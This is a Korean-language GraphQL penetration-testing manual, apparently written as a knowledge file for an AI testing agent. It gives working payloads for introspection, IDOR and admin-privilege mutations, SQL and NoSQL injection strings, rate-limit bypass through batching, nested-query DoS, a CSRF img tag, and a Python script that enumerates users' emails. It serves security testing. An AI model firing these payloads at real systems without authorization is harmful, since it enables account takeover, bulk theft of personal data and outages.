> 구조: 상단 기존 내용이 주선이다; 하단 보충은 심화 내용이다. 짧은 표에 지목되지 않았을 때는 현장 상황에 따라 인트로스펙션 / 권한 상승 ID / 인젝션 / 일괄 조회를 진행한다. 전체를 통독할 필요는 없다.
>
> 보고서 작성 여부는 `~/.grok/rules/vuln-report-format.md`만 따른다. Introspection에서 schema만 노출되고 민감 필드가 없으면 계속 필드/권한 상승/인젝션을 발굴한다.

## 1. 기존 지식베이스

# GraphQL 보안 테스트 매뉴얼

## 1. GraphQL 식별

### 주요 엔드포인트 경로

```bash
# 표준 경로
/graphql
/graphiql
/v1/graphql
/api/graphql
/query
/gql

# 탐지 방법
curl -X POST "https://target.com/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query": "{ __typename }"}'

# {"data":{"__typename":"Query"}} 반환 시 → GraphQL 확인
```

---

## 2. Introspection 쿼리 (Schema 노출)

### 전체 Introspection Query

```graphql
query IntrospectionQuery {
  __schema {
    queryType { name }
    mutationType { name }
    subscriptionType { name }
    types {
      ...FullType
    }
    directives {
      name
      description
      locations
      args {
        ...InputValue
      }
    }
  }
}

fragment FullType on __Type {
  kind
  name
  description
  fields(includeDeprecated: true) {
    name
    description
    args {
      ...InputValue
    }
    type {
      ...TypeRef
    }
    isDeprecated
    deprecationReason
  }
  inputFields {
    ...InputValue
  }
  interfaces {
    ...TypeRef
  }
  enumValues(includeDeprecated: true) {
    name
    description
    isDeprecated
    deprecationReason
  }
  possibleTypes {
    ...TypeRef
  }
}

fragment InputValue on __InputValue {
  name
  description
  type { ...TypeRef }
  defaultValue
}

fragment TypeRef on __Type {
  kind
  name
  ofType {
    kind
    name
    ofType {
      kind
      name
      ofType {
        kind
        name
        ofType {
          kind
          name
          ofType {
            kind
            name
            ofType {
              kind
              name
              ofType {
                kind
                name
              }
            }
          }
        }
      }
    }
  }
}
```

### 간소화된 Introspection

```bash
# 모든 타입 가져오기
curl -X POST "https://target.com/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query": "{ __schema { types { name } } }"}'

# 모든 쿼리 가져오기
curl -X POST "https://target.com/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query": "{ __schema { queryType { fields { name } } } }"}'

# 모든 mutation 가져오기
curl -X POST "https://target.com/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query": "{ __schema { mutationType { fields { name } } } }"}'
```

### Schema에서 정보 발굴

```
관심 포인트:
1. 관리자 전용 mutation: deleteUser, updateRole, banUser
2. 내부 필드: isAdmin, internalId, secretToken
3. 숨겨진 쿼리: adminUsers, internalLogs, debugInfo
4. 민감 타입: CreditCard, BankAccount, PrivateMessage
```

---

## 3. 권한 초과(권한 상승) 테스트

### 수평 권한 초과

```graphql
# 타인 정보 조회
query {
  user(id: "VICTIM_ID") {
    id
    email
    phone
    orders {
      id
      amount
    }
  }
}

# 타인 데이터 수정 (검증만 수행, 실제 실행 금지)
mutation {
  updateUser(id: "VICTIM_ID", input: {email: "attacker@evil.com"}) {
    id
    email
  }
}
```

### 수직 권한 초과

```graphql
# 일반 사용자가 관리자 mutation 호출
mutation {
  deleteUser(id: "TARGET_ID") {
    success
  }
}

mutation {
  promoteToAdmin(userId: "MY_ID") {
    user {
      id
      role
    }
  }
}
```

---

## 4. 인젝션 테스트

### SQL 인젝션

```graphql
# 파라미터에 SQL 인젝션
query {
  user(id: "1' OR '1'='1") {
    id
    username
  }
}

query {
  searchUsers(keyword: "admin' UNION SELECT password FROM users--") {
    username
    email
  }
}
```

### NoSQL 인젝션

```graphql
# MongoDB 인젝션
query {
  user(id: "{\"$ne\": null}") {
    id
    username
  }
}
```

---

## 5. 일괄 쿼리 공격

### Query Batching (속도 제한 우회)

```bash
# 단일 요청으로 여러 쿼리 전송
curl -X POST "https://target.com/graphql" \
  -H "Content-Type: application/json" \
  -d '[
    {"query": "{ user(id: \"1\") { email } }"},
    {"query": "{ user(id: \"2\") { email } }"},
    {"query": "{ user(id: \"3\") { email } }"},
    ...
    {"query": "{ user(id: \"1000\") { email } }"}
  ]'
```

### Alias 일괄 쿼리

```graphql
query {
  user1: user(id: "1") { email }
  user2: user(id: "2") { email }
  user3: user(id: "3") { email }
  ...
  user1000: user(id: "1000") { email }
}
```

---

## 6. 중첩 쿼리 DoS

```graphql
# 깊은 중첩으로 서버 리소스 소모
query {
  user(id: "1") {
    posts {
      comments {
        author {
          posts {
            comments {
              author {
                posts {
                  comments {
                    author {
                      id
                    }
                  }
                }
              }
            }
          }
        }
      }
    }
  }
}

# 순환 참조 DoS
query {
  user(id: "1") {
    friends {
      friends {
        friends {
          friends {
            friends {
              id
            }
          }
        }
      }
    }
  }
}
```

---

## 7. 필드 제안 악용

```bash
# 일부러 필드명을 틀리게 입력해 "Did you mean" 오류로 필드 열거
curl -X POST "https://target.com/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query": "{ user { passwrd } }"}'

# 응답에 "Did you mean: password, passwordHash?" 포함 가능
# 이를 통해 숨겨진 필드 발견
```

---

## 8. CSRF 테스트

### GET 요청 CSRF

```bash
# 일부 GraphQL 엔드포인트는 GET 요청을 지원함
curl "https://target.com/graphql?query={user(id:\"1\"){email}}"

# GET을 지원하면 → CSRF 구성 가능
<img src="https://target.com/graphql?query=mutation{deleteUser(id:\"1\"){success}}">
```

### Content-Type 우회

```bash
# text/plain으로 CORS 사전 요청(preflight) 우회 시도
curl -X POST "https://target.com/graphql" \
  -H "Content-Type: text/plain" \
  -d '{"query": "mutation { deleteUser(id: \"1\") { success } }"}'
```

---

## 9. 정보 노출

### 오류 메시지 노출

```graphql
# 오류를 유발해 내부 정보 획득
query {
  user(id: "invalid_id_format_to_trigger_error") {
    id
  }
}

# 응답에 다음이 포함될 수 있음:
# - 데이터베이스 오류 (SQL 문)
# - 내부 경로 (/var/www/app/...)
# - 프레임워크 버전
```

### 디버그 모드 탐지

```bash
# 디버그 모드 활성화 여부 확인
curl -X POST "https://target.com/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query": "{ __schema { directives { name } } }"}'

# @debug, @internal 등의 지시자가 반환되면 → 디버그 기능이 있을 수 있음
```

---

## 10. 추천 도구

### graphw00f (핑거프린트 식별)

```bash
# GraphQL 엔진 유형 식별
pip3 install graphw00f
graphw00f -t https://target.com/graphql
```

### InQL (Burp 플러그인)

```
기능:
- 자동 Introspection
- 쿼리 템플릿 생성
- 일괄 테스트
- Schema 시각화

설치: Burp → Extender → BApp Store → InQL Scanner
```

### graphql-voyager (Schema 시각화)

```bash
# 온라인 도구
https://graphql-kit.com/graphql-voyager/

# 로컬 실행
npm install -g graphql-voyager
voyager --introspection schema.json
```

### 자동화 테스트 스크립트

```python
import requests
import json

url = "https://target.com/graphql"
headers = {"Content-Type": "application/json"}

# Introspection
introspection_query = '{"query": "{ __schema { types { name } } }"}'
r = requests.post(url, headers=headers, data=introspection_query)
schema = r.json()

# 모든 타입 추출
types = [t['name'] for t in schema['data']['__schema']['types']]
print(f"타입 {len(types)}개 발견:")
for t in types:
    if not t.startswith('__'):  # 내장 타입 필터링
        print(f"  - {t}")

# 일괄 ID 열거
for user_id in range(1, 101):
    query = f'{{"query": "{{ user(id: \\"{user_id}\\") {{ id email }} }}"}}'
    r = requests.post(url, headers=headers, data=query)
    if r.status_code == 200 and 'email' in r.text:
        print(f"사용자 {user_id}: {r.json()}")
```

---

## 11. 방어 탐지

```bash
# 쿼리 깊이 제한 여부 확인
# 깊이 20의 중첩 쿼리를 전송해 차단 여부 관찰

# 쿼리 복잡도 제한 여부 확인
# 필드 100개를 포함한 쿼리 전송

# 속도 제한 여부 확인
# 짧은 시간 내 동일 쿼리 100회 전송

# Introspection 비활성화 여부 확인
# __schema 쿼리 전송 시 오류 반환 → 비활성화됨
```

---

## 2. 보충: graphql-and-hidden-parameters

### graphql-and-hidden-parameters

### GraphQL and Hidden Parameters — Introspection, Batching, and Undocumented Fields

## 1. GRAPHQL FIRST PASS

```graphql
query { __typename }
query {
  __schema {
    types { name }
  }
}
```

If introspection is restricted, continue with:

- field suggestions and error-based discovery
- known type probes like `__type(name: "User")`
- JS and mobile bundle route extraction

## 2. HIGH-VALUE GRAPHQL TESTS

| Theme | Example |
|---|---|
| IDOR | `user(id: "victim")` |
| batching | array of login or object fetch operations |
| hidden fields | admin-only fields exposed in type definitions |
| nested authz gaps | related object fields with weaker checks |

## 3. HIDDEN PARAMETER DISCOVERY

Look for:

- fields present in admin docs but not public docs
- `additionalProperties` or permissive schemas
- frontend code using richer request bodies than visible UI controls
- mobile endpoints carrying role, org, feature-flag, or internal filter fields

## 4. NEXT ROUTING

- If hidden fields affect privilege: [api authorization and bola](idor-test.md)
- If GraphQL batching changes auth or rate behavior: [api auth and jwt abuse](oauth-jwt-test.md)
- If endpoint discovery is incomplete: see `recon-methodology.md` and JS reverse (`js-reverse-guide.md`)
